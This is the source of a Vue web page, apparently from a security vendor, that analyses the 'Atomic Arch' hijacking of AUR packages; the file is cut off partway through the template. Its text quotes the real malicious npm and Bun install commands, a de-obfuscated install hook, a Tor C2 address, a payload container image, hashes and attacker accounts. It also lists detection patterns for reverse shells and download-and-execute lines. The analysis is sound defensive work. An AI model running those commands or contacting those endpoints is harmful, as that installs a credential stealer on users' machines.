<script setup lang="ts">
import MkCta from '@/components/marketing/mk-cta.vue'
import MkHero from '@/components/marketing/mk-hero.vue'
import SeoPageLayout from '@/components/SeoPageLayout.vue'
import { useVdbConsoleStore } from '@/stores/vdb-console'
import { useGA4 } from '@shared/ga4-client'
import { axisTextColour, categoricalColours, resolveToken } from '@shared/marketing-chart-palette'
import { useIntersectionObserver } from '@vueuse/core'
import type { ApexOptions } from 'apexcharts'
import { computed, onMounted, ref } from 'vue'
import VueApexCharts from 'vue3-apexcharts'
import { PACKAGE_FIREWALL_REGISTRY_COUNT, VDB_SOURCES } from '@shared/marketing-counts'

const ga4 = useGA4()
const vdbStore = useVdbConsoleStore()

interface Actor {
    platform: string
    identifier: string
    actorType: string
    displayName?: string
    email?: string
    keyEmails?: string
    profileUrl?: string
    threatCount: number
    edgeCount: number
    firstSeen: number
    lastSeen: number
}

interface IocGroup {
    iocType: string
    total: number
    truncated: number
    values: string[]
}

interface CampaignCard {
    key: string
    name: string
    ecosystem: string
    startDate: string
    headline: boolean
    description: string
    actorCount: number
    actorsShown: number
    iocCount: number
    cveCount: number
    packageCount: number
    actors: Actor[]
    iocs: IocGroup[]
}

interface MalwareCampaignsResponse {
    timestamp: number
    campaigns: CampaignCard[]
}

const data = ref<MalwareCampaignsResponse | null>(null)
const loading = ref(true)
const errored = ref(false)

async function fetchCampaigns(): Promise<void> {
    if (!vdbStore.token) {
        const ok = await vdbStore.fetchToken()
        if (!ok || !vdbStore.token) {
            loading.value = false
            errored.value = true

            return
        }
    }
    try {
        const resp = await fetch('/api/vdb/v2/malware-campaigns', {
            headers: { Authorization: `Bearer ${vdbStore.token}` },
        })

        if (resp.ok) data.value = await resp.json() as MalwareCampaignsResponse
        else errored.value = true
    }
    catch {
        errored.value = true
    }
    finally {
        loading.value = false
    }
}

function fmt(n: number): string {
    if (n >= 1_000_000) return `${(n / 1_000_000).toFixed(1).replace(/\.0$/, '')}M`
    if (n >= 1_000) return `${(n / 1_000).toFixed(1).replace(/\.0$/, '')}K`

    return String(n)
}

const IOC_LABELS: Record<string, string> = {
    'package-name': 'Malicious packages',
    'typosquat': 'Typosquats',
    'file-hash': 'File hashes',
    'domain': 'C2 / exfil domains',
    'ipv4': 'C2 IP addresses',
    'url': 'Payload / exfil URLs',
    'onion': 'Tor (.onion) endpoints',
    'install-command': 'Install commands',
    'container-image': 'Container images',
    'commit-author': 'Commit-author identities',
    'exfil-endpoint': 'Exfil endpoints',
    'wallet': 'Crypto wallets',
}

function iocLabel(t: string): string {
    return IOC_LABELS[t] ?? t
}

// This page is scoped to one campaign family: the Atomic Arch AUR compromise and
// its npm payload arm, plus anything in the VDB attributed to Arch / the AUR.
// Both the original keys and the 2026-06-16 consolidated slugs are accepted so a
// feed rename never drops an arm.
const ARCH_KEYS = new Set([
    'atomic-arch-aur',
    'atomic-arch-npm',
    'aur-impostors',
    'aur-payload-fardewoak',
])

const campaigns = computed<CampaignCard[]>(() =>
    (data.value?.campaigns ?? []).filter(c => ARCH_KEYS.has(c.key) || c.ecosystem === 'aur'),
)

const orderedArms = computed(() => campaigns.value.slice().sort((a, b) => Number(b.headline) - Number(a.headline)))

const payloadDegraded = computed(() => !loading.value && (errored.value || campaigns.value.length === 0))

// Hero figures, derived only from the Arch/AUR campaign set, not the whole VDB.
const totalActors = computed(() => campaigns.value.reduce((s, c) => s + c.actorCount, 0))
const totalIocs = computed(() => campaigns.value.reduce((s, c) => s + c.iocCount, 0))

// Malicious-package count = minted advisory records (one per hijacked package),
// NOT packageCount (only the package-name IOC subset, ~0 for the AUR arm).
// cveCount is the figure that actually reflects the campaign's scale.
const totalRecords = computed(() => campaigns.value.reduce((s, c) => s + c.cveCount, 0))

// Hero shows three live, accurate, story-defining figures, all derived from the
// scoped Arch/AUR campaign set the feed returns:
//   • cveCount   → minted malicious-package records (the scale of the compromise)
//   • actorCount → linked attacker / hijacker accounts
//   • iocCount   → structured indicators of compromise retained for blocking
// Verified against prod 2026-06-15: the feed's scoped iocCount (5 AUR + 9 npm)
// matches the MalwareIoc table exactly for these campaigns, so it is safe and
// honest on the hero, no rollup undercount. The old "Attack arms" tile (a flat
// "2") was dropped as meaningless. Zero-valued metrics are dropped, never "0".
const heroStats = computed(() => [
    { value: totalRecords.value, label: 'Malicious packages' },
    { value: totalActors.value, label: 'Linked attacker accounts' },
    { value: totalIocs.value, label: 'Indicators retained' },
].filter(s => s.value > 0).slice(0, 3))

function campaignEmails(c: CampaignCard): string[] {
    const set = new Set<string>()
    for (const a of c.actors) {
        if (a.email) set.add(a.email)
        if (a.keyEmails) for (const e of a.keyEmails.split(',')) { const t = e.trim(); if (t) set.add(t) }
    }

    return [...set]
}

// ── IOC-by-type donut, computed from the scoped campaign set ─────────────────
// Colours come from the marketing chart palette in its fixed order. Types past the
// sixth fold into "Other" (the palette's grey), so a hue is never generated or reused.
const DONUT_NAMED = 6

const iocEntries = computed<[string, number][]>(() => {
    const m: Record<string, number> = {}
    for (const c of campaigns.value) for (const g of c.iocs) m[g.iocType] = (m[g.iocType] ?? 0) + g.total

    const sorted = Object.entries(m).sort((a, b) => b[1] - a[1])
    if (sorted.length <= DONUT_NAMED + 1) return sorted

    const rest = sorted.slice(DONUT_NAMED).reduce((s, [, v]) => s + v, 0)

    return [...sorted.slice(0, DONUT_NAMED), [`other`, rest]]
})

const iocDonutOptions = computed<ApexOptions>(() => ({
    chart: { type: 'donut', fontFamily: 'inherit', foreColor: axisTextColour() },
    labels: iocEntries.value.map(([t]) => (t === `other` ? `Other` : iocLabel(t))),
    colors: categoricalColours(iocEntries.value.length),
    legend: { position: 'bottom' },
    dataLabels: { enabled: true, formatter: (val: number) => `${Math.round(val)}%` },
    plotOptions: { pie: { donut: { labels: { show: true, total: { show: true, label: 'IOC samples', formatter: () => fmt(totalIocs.value) } } } } },
    stroke: { width: 2, colors: [resolveToken(`--vx-white`)] },
    tooltip: { y: { formatter: (v: number) => `${v.toLocaleString()} indicators` } },
}))

const iocDonutSeries = computed(() => iocEntries.value.map(([, v]) => v))

// ── CSV export (scoped to this campaign family) ──────────────────────────────
function csvCell(value: string | number): string {
    const s = String(value ?? '')

    return /[",\r\n]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s
}

function downloadCsv(): void {
    if (!campaigns.value.length) return
    const lines = ['campaign,ecosystem,row_type,platform_or_iocType,identifier_or_value,email,threatCount']
    for (const c of campaigns.value) {
        for (const a of c.actors) lines.push([c.name, c.ecosystem, 'actor', a.platform, a.identifier, a.email ?? a.keyEmails ?? '', a.threatCount].map(csvCell).join(','))
        for (const g of c.iocs) for (const v of g.values) lines.push([c.name, c.ecosystem, 'ioc', g.iocType, v, '', ''].map(csvCell).join(','))
    }
    const blob = new Blob([lines.join('\n')], { type: 'text/csv;charset=utf-8' })
    const url = URL.createObjectURL(blob)
    const a = document.createElement('a')

    a.href = url
    a.download = 'vulnetix-atomic-arch-iocs.csv'
    a.click()
    URL.revokeObjectURL(url)
    ga4.trackInteraction('ioc_csv_download', 'engagement', 'article_atomic_arch')
}

function trackFirewallCta(): void {
    ga4.trackEvent('article_interaction', { article: 'atomic-arch', interaction: 'package_firewall_cta' })
}

// ── Attack chain (static, sourced) ───────────────────────────────────────────
const chain = [
    { n: 1, t: 'Takeover + orphan adoption', d: 'Attackers hijack existing maintainer accounts and adopt orphaned (abandoned) packages, keeping their trusted names and histories. The malicious revision rewrites the Maintainer field and PKGBUILD contributor lines to attacker handles.' },
    { n: 2, t: 'PKGBUILD / .install weaponised', d: 'A build or post-install step fetches a second stage. Early waves: `npm install atomic-lockfile minimist chalk` (minimist/chalk are decoys) and `bun install js-digest`. A follow-on wave hid it in an obfuscated .install hook that de-quotes to `cd /tmp && bun add ansi-colors nextfile-js` (ansi-colors is the decoy) to dodge `git log -S "bun"`. makepkg runs it on the victim\'s machine.' },
    { n: 3, t: 'Stealer (deps) + eBPF rootkit', d: 'The npm preinstall hook (./src/hooks/deps) runs a bundled ELF named deps: a credential stealer aimed at developer machines: browser/Electron data, Slack, Teams, Discord, GitHub, npm, Vault, Docker/Podman, SSH keys, VPN material and shell histories. It persists via a systemd service (system-wide as root, a user service otherwise) and, with privileges, an optional eBPF rootkit that hides PIDs/sockets.' },
    { n: 4, t: 'Exfil over Tor', d: 'The agent beacons to a Tor hidden service (POST /api/agent), pulls stages from /bin/linux, and uploads harvested data (POST /upload, also seen via temp.sh).' },
]

// ── Affected AUR packages ────────────────────────────────────────────────────
// A representative sample across the npm wave and the bun wave (the latter
// surfaced with `git log --all -S 'b"u"n"'` once the obfuscation split "bun").
// The ruby-* entries are from the aur-general thread; each name is verifiable in
// cgit by its commit. Not the full set; the thread has the canonical list.
const affectedPackages = [
    'alvr',
    'inadyn-mt',
    'htbrowser-bin',
    'puppy-browser',
    'iceweasel',
    'firefox-floccus',
    'firefox-esr-noscript',
    'beaker-browser-git',
    'aura-browser',
    'catalyst5-browser',
    'deno-git',
    'hack-browser-data-git',
    'librewolf-extension-vimiumc-bin',
    'librewolf-extension-protonpass-bin',
    'privacy-redirect-git',
    'nem-wallet',
    'nanocurrency',
    'btdex-git',
    'chia-git',
    'concordium-desktop-wallet-testnet-bin',
    'claymore-miner-bin',
    'algorand-devtools-bin',
    'amfora-favicons-git',
    'atto-bin',
    'felida-bin',
    'npm-accel',
    'nodejs-nodemailer',
    'nodejs-ws',
    'nodejs-browser-sync',
    'nodejs-json-to-js',
    'nodejs-jscs',
    'nodejs-qunit',
    'nodejs-pkg',
    'nodejs-jsfmt',
    'nodejs-vim-debugger',
    'nodejs-sweet',
    'nodejs-dicy-cli',
    'just-js',
    'cl-javascript',
    'cl-parse-js',
    'cl-parenscript',
    'ctjs-bin',
    'plasma6-applets-fancytasks',
    'kmorph',
    'kibana6',
    'kcmlaptop',
    'gjs-git',
    'fontfinder',
    'hudkit-wayland',
    'nitrogen-git',
    'openlayers',
    'edfbrowser-git',
    'playhouse-git',
    'neovim-telescope-file-browser-git',
    'python-django-js-asset',
    'certbox-bin',
    'ruby-oauth',
    'ruby-activerecord',
    'ruby-activemodel',
    'ruby-thread_safe',
    'libgdata',
    'python-future',
    'gdl',
]

// ── Every processor technique, as its own deep-dive ──────────────────────────
// Mechanism = what the engine actually does (internal/aurdetect + internal/aur
// in vdb-manager). Caught = what it surfaced for Atomic Arch. Samples are VDB /
// evidence-list values, shown consistently as samples.
interface Technique {
    phase: 'Detection' | 'Attribution' | 'Indicators'
    id: string
    title: string
    mechanism: string
    caught: string
    samples?: string[]
    limitation?: string
    source?: { label: string; url: string }
}

const techniques: Technique[] = [
    // ── Detection ────────────────────────────────────────────────────────────
    {
        phase: 'Detection', id: 'pkgbuild-patterns', title: 'PKGBUILD shell-pattern analysis',
        mechanism: 'A Go port of the traur ruleset (MIT) compiles 239 RE2 patterns and matches them against the whole PKGBUILD: download-and-execute (curl | bash), reverse shells (/dev/tcp), eval-of-base64, and an injected package-manager install in the build() / post-install stage. Any single factual hit sets isMaliciousPackage = true.',
        caught: 'The hijacked PKGBUILDs added a build-time package fetch. The early waves were plain one-liners (npm and Bun); once those were being grepped for, a follow-on wave moved the call into an obfuscated .install hook (see Shell-obfuscation, below). Same intent, harder to read.',
        samples: ['npm install atomic-lockfile minimist chalk', 'bun install js-digest'],
        limitation: 'minimist and chalk on the npm line are legitimate decoy dependencies; only atomic-lockfile is malicious. A rule that flagged the whole line would over-report.',
        source: { label: 'Sonatype analysis', url: 'https://www.sonatype.com/blog/atomic-arch-npm-campaign-adds-malicious-dependency' },
    },
    {
        phase: 'Detection', id: 'install-script', title: 'Install-script (.install) analysis',
        mechanism: 'The same rule families plus an IS- prefixed pass run against any *.install hook (post_install / post_upgrade), where code executes with the user\'s privileges outside the build sandbox.',
        caught: 'The follow-on wave\'s lever. It shipped a generated `<pkg>-deps.install` whose obfuscated post_install runs the Bun fetch, for example htbrowser-bin-deps.install. Moving the payload from build() into a post-install hook is precisely the pivot this pass exists to cover.',
        samples: ['htbrowser-bin-deps.install', 'post_install() runs the obfuscated bun add'],
        source: { label: 'AUR cgit commit (htbrowser-bin)', url: 'https://aur.archlinux.org/cgit/aur.git/commit/?h=htbrowser-bin' },
    },
    {
        phase: 'Detection', id: 'source-url', title: 'Source-URL & exfil-endpoint analysis',
        mechanism: 'Source and network strings are matched for Tor (.onion), dynamic-DNS, URL shorteners, paste sites, Discord/Telegram webhooks and tunnel services, the hosts a build script has no honest reason to contact.',
        caught: 'The payload\'s command-and-control was a Tor hidden service, captured as an onion IOC on the campaign record.',
        samples: ['olrh4mibs62l6kkuvvjyc5lrercqg5tz543r4lsw3o6mh5qb7g7sneid.onion'],
        limitation: 'Plain http:// sources were deliberately demoted from "evidence" to "context" after they produced a false positive on a benign formula; weak transport is a hygiene smell, not proof of malware.',
        source: { label: 'ioctl.fail teardown', url: 'https://ioctl.fail/preliminary-analysis-of-aur-malware/' },
    },
    {
        phase: 'Detection', id: 'gtfobins', title: 'GTFOBins / living-off-the-land analysis',
        mechanism: '95 GTFOBins rules detect trusted interpreters and utilities (node, ruby, nc, tar --checkpoint-action, find -exec) bent into download, execute or reverse-shell primitives.',
        caught: 'The second stage runs through Node, a signed and expected interpreter, which is exactly why "it\'s just node" is not reassuring. The malice is in what it executes, not which binary executes it.',
    },
    {
        phase: 'Detection', id: 'shell-obfuscation', title: 'Shell-obfuscation analysis',
        mechanism: 'Beyond regex: it resolves adjacent-quote char-splitting, ANSI-C hex/octal quoting, variable concatenation and printf/echo char-by-char construction that assemble a command only at shell-parse time, plus long hex/base64 blobs and high-entropy heredocs.',
        caught: 'The headline trick of the follow-on wave. Once defenders began grepping AUR history for "bun" and "npm install", a later wave hid the call in a .install hook with every token split, so the literal strings never appear. Decoded, htbrowser-bin-deps.install runs `cd /tmp && bun add ansi-colors nextfile-js`, and ansi-colors is a popular, legitimate decoy (the Bun-wave analogue of minimist/chalk); nextfile-js is the payload. It beats `git log -S "bun"`; it does not beat a resolver that unquotes the string.',
        samples: ['b"u"n  a"d"d  →  "bun add"', 'decoded:  cd /tmp && bun add ansi-colors nextfile-js'],
        limitation: 'Calling it "obfuscation" is generous; it is string-splitting and hex escapes a careful reader can still parse. Its only real win is beating substring search (grep, `git log -S "bun"`). The failure mode is not that it is unreadable; it is that almost nobody reads the .install at all. Fittingly, the second wave was first surfaced by a community member running a local LLM over AUR diffs.',
        source: { label: 'AUR cgit commit (htbrowser-bin)', url: 'https://aur.archlinux.org/cgit/aur.git/commit/?h=htbrowser-bin' },
    },
    {
        phase: 'Detection', id: 'name-typosquat', title: 'Name typosquat & impersonation',
        mechanism: 'Levenshtein distance and suffix heuristics against a popular-package list, skipping well-established packages by install count.',
        caught: 'The payload names lean on lockfile/hashing semantics to read as routine tooling; analysts describe atomic-lockfile as "typosquat-adjacent" rather than a clean clone of one well-known package.',
        samples: ['atomic-lockfile', 'lockfile-js', 'js-digest'],
        limitation: 'A weakness, honestly: these are plausible-looking new names, not close edits of a single popular package, so pure edit-distance typosquatting is a soft signal here. The build-time fetch (above) is the hard evidence.',
    },
    {
        phase: 'Detection', id: 'checksum', title: 'Checksum analysis (context)',
        mechanism: 'Flags missing checksum arrays, all-SKIP integrity, and weak md5/sha1. Emitted as context, not evidence; a sloppy PKGBUILD is not automatically a malicious one.',
        caught: 'A risk signal recorded on package records; on its own it never mints an advisory.',
    },
    {
        phase: 'Detection', id: 'bin-source', title: '-bin source verification',
        mechanism: 'For -bin packages, the download host is compared to the declared upstream. A different GitHub org or domain than the project it claims to be is a strong tampering signal.',
        caught: 'The campaign\'s container payload was hosted under an attacker GHCR namespace, not the impersonated project\'s org.',
        samples: ['ghcr.io/fardewoak/nodejs-argo/herbsobering430'],
    },
    {
        phase: 'Detection', id: 'orphan-takeover', title: 'Orphan-takeover & git-history analysis',
        mechanism: 'Detects an adopted/changed maintainer whose latest commit author is absent from prior history, single-commit packages, and sudden author changes: the fingerprint of a hijack rather than organic maintenance.',
        caught: 'The defining move of this campaign: existing accounts taken over, the Maintainer field rewritten, a new author appearing only on the malicious revision.',
        source: { label: 'AUR cgit history', url: 'https://aur.archlinux.org/cgit/aur.git/log/?h=runescape-launcher' },
    },
    {
        phase: 'Detection', id: 'pkgbuild-diff', title: 'PKGBUILD-diff analysis',
        mechanism: 'The latest revision is diffed against the prior one: newly introduced high-severity patterns, checksums removed or switched to SKIP, source domains changed, and network code that simply was not there before.',
        caught: 'The malicious install step appears as a clean addition in the diff against the last-good revision, the most legible evidence the AUR offers, and it is public.',
        source: { label: 'AUR cgit diff', url: 'https://aur.archlinux.org/cgit/aur.git/log/?h=runescape-launcher' },
    },

    // ── Attribution ───────────────────────────────────────────────────────────
    {
        phase: 'Attribution', id: 'maintainer-actor', title: 'Maintainer field → actor',
        mechanism: 'On a malicious revision the current AUR Maintainer is treated as the actor (high confidence), because the attacker overwrote it. The original submitter is kept only as provenance, low confidence when a takeover is detected, since they are the likely victim.',
        caught: 'The impostor handle and the contributor email it swapped in. The inadyn-mt commit is the pattern in one line: Maintainer changes from Marcin Wieczorek <marcin@marcin.co> (the real maintainer, a victim) to <vyindpettersen@gmail.com>, with depends=(bun) and a new install hook added in the same diff.',
        samples: ['aur:cypriangula', 'cypriangula@gmail.com', 'vyindpettersen@gmail.com (inadyn-mt)'],
        limitation: 'This is an attacker-supplied identity. A free-mail address typed into a hijacked metadata field is not a person; it is what the attacker chose to write. We attribute the account, not a human.',
        source: { label: 'arch-general disclosure', url: 'https://lists.archlinux.org/archives/list/aur-general@lists.archlinux.org/thread/FGXPCB3ZVCJIV7FX323SBAX2JHYB7ZS4/' },
    },
    {
        phase: 'Attribution', id: 'commit-author', title: 'Commit-author linkage (and victim exclusion)',
        mechanism: 'The author of the latest (malicious) commit is linked as an actor with the commit hash; prior authors are the legitimate history and are never linked. Across the npm arm, the publisher and the container owner are linked as the same operation.',
        caught: 'The npm publisher, the GHCR owner, and a recovered commit-author handle on the payload.',
        samples: ['npm:herbsobering', 'github:fardewoak', 'commit-author:PLYSHKA'],
        limitation: 'PLYSHKA and the npm-arm hashes come from community IOC lists, not our own reversing; we ingest and cite them, we do not claim to have first-sourced them.',
        source: { label: 'lenucksi/aur-malware-check', url: 'https://github.com/lenucksi/aur-malware-check' },
    },
    {
        phase: 'Attribution', id: 'victim-vs-actor', title: 'Victim-vs-actor discipline',
        mechanism: 'Impersonated legitimate maintainers and forged identities are explicitly excluded from the actor set, so an account listed as an actor is an attacker, not a target.',
        caught: 'Real maintainers whose names were forged onto malicious revisions are recorded as victims and kept out of attribution entirely.',
        limitation: 'This is a judgement call. Excluding victims is the honest choice, but it means some campaigns end up group-attributed with no named operator; absence of an actor row is not absence of an actor.',
    },

    // ── Indicators ────────────────────────────────────────────────────────────
    {
        phase: 'Indicators', id: 'ioc-extraction', title: 'IOC extraction & retention',
        mechanism: 'Every minted malicious record is mined for indicators: file hashes, Tor/onion and exfil endpoints, install commands, container images, commit-author handles and malicious package names, deduplicated and retained against the record.',
        caught: 'The durable artefacts that outlive any single package name. Network: the Tor C2 (POST /api/agent, staging /bin/linux, /upload exfil), temp.sh uploads, and a 127.0.0.1 local proxy/control layer. Host: an eBPF rootkit pinning hidden_pids / hidden_names / hidden_inodes under /sys/fs/bpf (so /proc/net/tcp lies), systemd persistence (Restart=always, RestartSec=30, exec under /var/lib), and replacement of /usr/bin/monero-wallet-gui for wallet theft. Build-time: atomic-lockfile@1.4.2 via the src/hooks/deps npm preinstall hook.',
        samples: [
            'sha256:6144d433f8a0316869877b5f834c801251bbb936e5f1577c5680878c7443c98b',
            'sha256:7883bda1ff15425f2dbe622c45a3ae105ddfa6175009bbf0b0cad9bf5c79b316',
            'olrh4mibs62l6kkuvvjyc5lrercqg5tz543r4lsw3o6mh5qb7g7sneid.onion',
            'ghcr.io/fardewoak/nodejs-argo/herbsobering430',
            '/sys/fs/bpf: hidden_pids · hidden_names · hidden_inodes',
            'temp.sh  POST /upload  ·  127.0.0.1 proxy',
            'atomic-lockfile@1.4.2  ·  src/hooks/deps (npm preinstall)',
        ],
        source: { label: 'ioctl.fail: detection & response guidance', url: 'https://ioctl.fail/preliminary-analysis-of-aur-malware/' },
    },
]

const detectionTechniques = computed(() => techniques.filter(t => t.phase === 'Detection'))
const attributionTechniques = computed(() => techniques.filter(t => t.phase === 'Attribution'))
const indicatorTechniques = computed(() => techniques.filter(t => t.phase === 'Indicators'))

const sources = [
    { label: 'Arch Linux aur-general mailing list (disclosure thread)', url: 'https://lists.archlinux.org/archives/list/aur-general@lists.archlinux.org/thread/FGXPCB3ZVCJIV7FX323SBAX2JHYB7ZS4/' },
    { label: 'Phoronix, "Arch Linux AUR: More Than 1500 Packages"', url: 'https://www.phoronix.com/news/Arch-Linux-AUR-More-Than-1500' },
    { label: 'Sonatype, Atomic Arch npm campaign', url: 'https://www.sonatype.com/blog/atomic-arch-npm-campaign-adds-malicious-dependency' },
    { label: 'StepSecurity, 400 AUR packages hijacked', url: 'https://www.stepsecurity.io/blog/400-aur-packages-hijacked-atomic-arch-campaign' },
    { label: 'ioctl.fail (Wanos), preliminary analysis of the AUR malware', url: 'https://ioctl.fail/preliminary-analysis-of-aur-malware/' },
    { label: 'lenucksi/aur-malware-check, consolidated community IOC list', url: 'https://github.com/lenucksi/aur-malware-check' },
    { label: 'Linuxiac, AUR malware campaign coverage', url: 'https://linuxiac.com/arch-linux-aur-malware-campaign-hits-multiple-user-contributed-packages/' },
]

// ── Reconstructed investigation ───────────────────────────────────────────────
// A fact-based narrative reassembled from the rows we now hold, written to show
// how each finding *would* have surfaced, dead ends and false flags included.
// kind: 'beat' = forward progress; 'aside' = a dead end, distraction or open
// question kept in deliberately, because real investigations are mostly those.
interface Beat {
    n?: string
    title: string
    body: string
    kind: 'beat' | 'aside'
    tag?: string
}

const investigation: Beat[] = [
    {
        kind: 'beat', n: '01',
        title: 'A package that suddenly wanted npm',
        body: 'The loose thread is mundane. A perfectly ordinary AUR package, the kind you install once and forget, grows a build step that reaches for a JavaScript package manager. An AUR PKGBUILD has no honest reason to run `npm install` while building a native application. One package is a curiosity. The question that turns a curiosity into an investigation is the boring one: is this the only one?',
    },
    {
        kind: 'beat', n: '02',
        title: 'Grep the history, then cluster the diffs',
        body: 'The AUR is a public git forge, so the first move is free: walk the commit history and diff each latest revision against its last-good parent. The pattern that falls out is not one package but a shape, a recently adopted or hijacked maintainer, a single fresh commit, a build- or install-time fetch that was simply not there before. Clustering on that shape is what turns "a package" into "a campaign" and, eventually, into the roughly nineteen hundred records on this page.',
    },
    {
        kind: 'aside', tag: 'Dead end',
        title: 'The decoy dependencies that ate an afternoon',
        body: 'The install line reads `npm install atomic-lockfile minimist chalk`. minimist and chalk are two of the most-downloaded packages on the npm registry, so the instinct is to chase them, a compromised release? a typosquat of one of them? Both are clean. They are padding, chosen precisely because a reviewer\'s eye slides over familiar names. The malice is the one unfamiliar token sitting between them. Time spent auditing minimist was time the attacker budgeted for you to spend.',
    },
    {
        kind: 'beat', n: '03',
        title: 'atomic-lockfile, and the binary called "deps"',
        body: 'Stripping the decoys leaves atomic-lockfile@1.4.2. Its package.json wires a `preinstall` hook to `./src/hooks/deps`, an ELF dropped in under an innocuous, plural, build-noise name (deps, dependencies) so it reads as tooling in a process list. That is the stage-two delivery: the AUR PKGBUILD is only the loader. From here the artefact stops being shell and starts being a compiled binary, which is where the easy reading ends.',
    },
    {
        kind: 'aside', tag: 'False flag',
        title: 'The 127.0.0.1 that looked like the C2 and wasn\'t',
        body: 'Early strings pull a loopback address out of the binary and it is tempting to call it nothing, malware does not phone 127.0.0.1. Wrong on both counts. The real command channel is a Tor hidden service (an .onion, reached via a local proxy), and the loopback is the front door to that proxy, not a debug leftover. Dismissing it would have meant missing the egress design entirely. The lesson is the unglamorous one: localhost in a sample is a question, not an answer.',
    },
    {
        kind: 'beat', n: '04',
        title: 'Pulling the binary apart',
        body: 'The dropped ELF is a Rust credential stealer. It rakes SSH keys, GitHub and npm tokens, Vault and cloud credentials, Docker and Podman config, browser and Electron stores, Slack, Teams and Discord material, and shell histories, then exfiltrates over the Tor channel with temp.sh as a fallback drop. It persists via a systemd unit (Restart=always, RestartSec=30); run as root it additionally loads an eBPF rootkit that pins hidden_pids, hidden_names and hidden_inodes under /sys/fs/bpf so /proc and /proc/net/tcp lie about it. On a developer\'s box, the SSH keys and tokens are the crown jewels; the wallet theft (a swapped /usr/bin/monero-wallet-gui) is almost an afterthought.',
    },
    {
        kind: 'aside', tag: 'Open question',
        title: 'State actor or bored skid? Still unresolved',
        body: 'An eBPF rootkit and a Tor C2 read as capable. A campaign that lets two of the most famous npm packages sit in plain sight as decoys, reuses free-mail addresses, and gets caught by a hobbyist running a model over diffs reads as opportunistic. Both impressions are defensible and we cannot reconcile them from the artefacts alone. We resist the urge to round up to "sophisticated nation-state"; capability and tradecraft are different axes, and this campaign scores unevenly on each.',
    },
    {
        kind: 'beat', n: '05',
        title: 'The count keeps moving, and the strings start vanishing',
        body: 'Mid-investigation the package list is a moving target, and worse, a later wave stops matching the greps that found the first one. Searching history for `bun` or `npm install` quietly returns less than it should. That absence is itself the signal: the operators read the same public history the defenders did and adapted to it.',
    },
    {
        kind: 'aside', tag: 'Dead end',
        title: 'Chasing a package named "ansi-colors"',
        body: 'De-obfuscating a later `<pkg>-deps.install` hook (every token split with adjacent quotes and ANSI-C hex escapes, `b"u"n`, `$\'\\x63\'d`...) yields `cd /tmp && bun add ansi-colors nextfile-js`. ansi-colors is a real, popular package, so it gets chased exactly like minimist did, and exactly like minimist it is a decoy. The payload is nextfile-js, which is thinly documented enough that some of what gets written about it is inference dressed as fact. We mark it as the payload and say plainly where the sourcing thins out. The obfuscation itself is not clever, it is string-splitting a careful reader defeats in a minute; its only real win is beating substring search, and its real enabler is that almost nobody reads a post_install hook at all.',
    },
    {
        kind: 'beat', n: '06',
        title: 'Names in the metadata, and which ones are people',
        body: 'Attribution comes from the hijack itself. On a malicious revision the AUR Maintainer field has been overwritten, so the current value is the attacker\'s and the previous value is the victim. inadyn-mt is the pattern in one diff: maintainer flips from Marcin Wieczorek <marcin@marcin.co> (the real, impersonated maintainer) to <vyindpettersen@gmail.com>, with `depends=(bun)` and a fresh install hook added alongside. Across the npm arm the same operation surfaces as the publisher herbsobering, the GHCR owner fardewoak, and the handle cypriangula. We attribute the accounts. We do not pretend a free-mail address typed into a hijacked field is a known human.',
    },
    {
        kind: 'aside', tag: 'False trail',
        title: 'The upstream repos are victims, not infrastructure',
        body: 'It is tempting to treat every GitHub repo named in a malicious PKGBUILD as attacker infrastructure and link it as such. Most are the legitimate projects being impersonated, dragged in without their knowledge. Linking them as actors would defame the innocent and pollute the indicator set with noise. The processor keeps a hard victim-versus-actor line for exactly this; getting it wrong is how an "IOC list" becomes a libel generator.',
    },
    {
        kind: 'beat', n: '07',
        title: 'Where it lands',
        body: 'What survives the dead ends: on the order of nineteen hundred malicious AUR records and roughly three hundred and sixty linked actor accounts, a Rust stealer with an optional eBPF rootkit and a Tor C2, an npm second stage, and a clear hijack-versus-victim ledger. What it cost the ecosystem in trust is real. What it did not touch is worth saying as loudly: the official Arch repositories, signed and maintainer-gated, were never in scope, and neither were the curated overlays. The AUR is user content and always told you so. The fix is not "stop using the AUR", it is "read the PKGBUILD", which was always the deal.',
    },
]

// ── Scroll reveal ────────────────────────────────────────────────────────────
const incidentRef = ref<HTMLElement>()
const evidenceRef = ref<HTMLElement>()
const methodRef = ref<HTMLElement>()
const investRef = ref<HTMLElement>()
const techRef = ref<HTMLElement>()
const limitRef = ref<HTMLElement>()
const defenseRef = ref<HTMLElement>()

const incidentVisible = ref(false)
const evidenceVisible = ref(false)
const methodVisible = ref(false)
const investVisible = ref(false)
const techVisible = ref(false)
const limitVisible = ref(false)
const defenseVisible = ref(false)

useIntersectionObserver(incidentRef, ([{ isIntersecting }]) => { incidentVisible.value = isIntersecting })
useIntersectionObserver(evidenceRef, ([{ isIntersecting }]) => { evidenceVisible.value = isIntersecting })
useIntersectionObserver(methodRef, ([{ isIntersecting }]) => { methodVisible.value = isIntersecting })
useIntersectionObserver(investRef, ([{ isIntersecting }]) => { investVisible.value = isIntersecting })
useIntersectionObserver(techRef, ([{ isIntersecting }]) => { techVisible.value = isIntersecting })
useIntersectionObserver(limitRef, ([{ isIntersecting }]) => { limitVisible.value = isIntersecting })
useIntersectionObserver(defenseRef, ([{ isIntersecting }]) => { defenseVisible.value = isIntersecting })

onMounted(() => {
    ga4.trackPageView(window.location.pathname)
    fetchCampaigns()
})
</script>

<template>
    <SeoPageLayout
        vdb-data
        title="Atomic Arch: An AUR Supply-Chain Compromise, Reconstructed"
        description="Every detection, attribution and IOC-extraction technique the AUR processor uses, applied to the real campaign, with verifiable public sources and an honest account of the limits."
        keywords="Atomic Arch, AUR, Arch Linux, supply chain attack, PKGBUILD, threat actor, IOC, indicators of compromise, npm payload, atomic-lockfile, orphan takeover, makepkg, malware analysis, Vulnesis VDB"
    >
        <MkHero
            eyebrow="Research"
            meta="Campaign teardown · Arch / AUR · Updated 16 June 2026"
        >
            <template #title>
                Atomic Arch
            </template>
            <template #lede>
                <p class="mk-hero__lede">
                    June 2026: hundreds of <strong>AUR</strong> packages hijacked to drop a
                    <strong>Rust infostealer and eBPF rootkit</strong>, pulled in at build time via
                    <strong>npm and Bun</strong>.
                </p>
            </template>
        </MkHero>

        <!-- What happened -->
        <section
            ref="incidentRef"
            class="mk-section reveal-band"
            data-band="cream"
            :class="{ 'animate-in': incidentVisible }"
        >
            <div class="mk-wrap">
                <div
                    class="stat-tiles mk-g3"
                    aria-live="polite"
                >
                    <template v-if="loading">
                        <div
                            v-for="n in 3"
                            :key="n"
                            class="mk-card stat-tile"
                        >
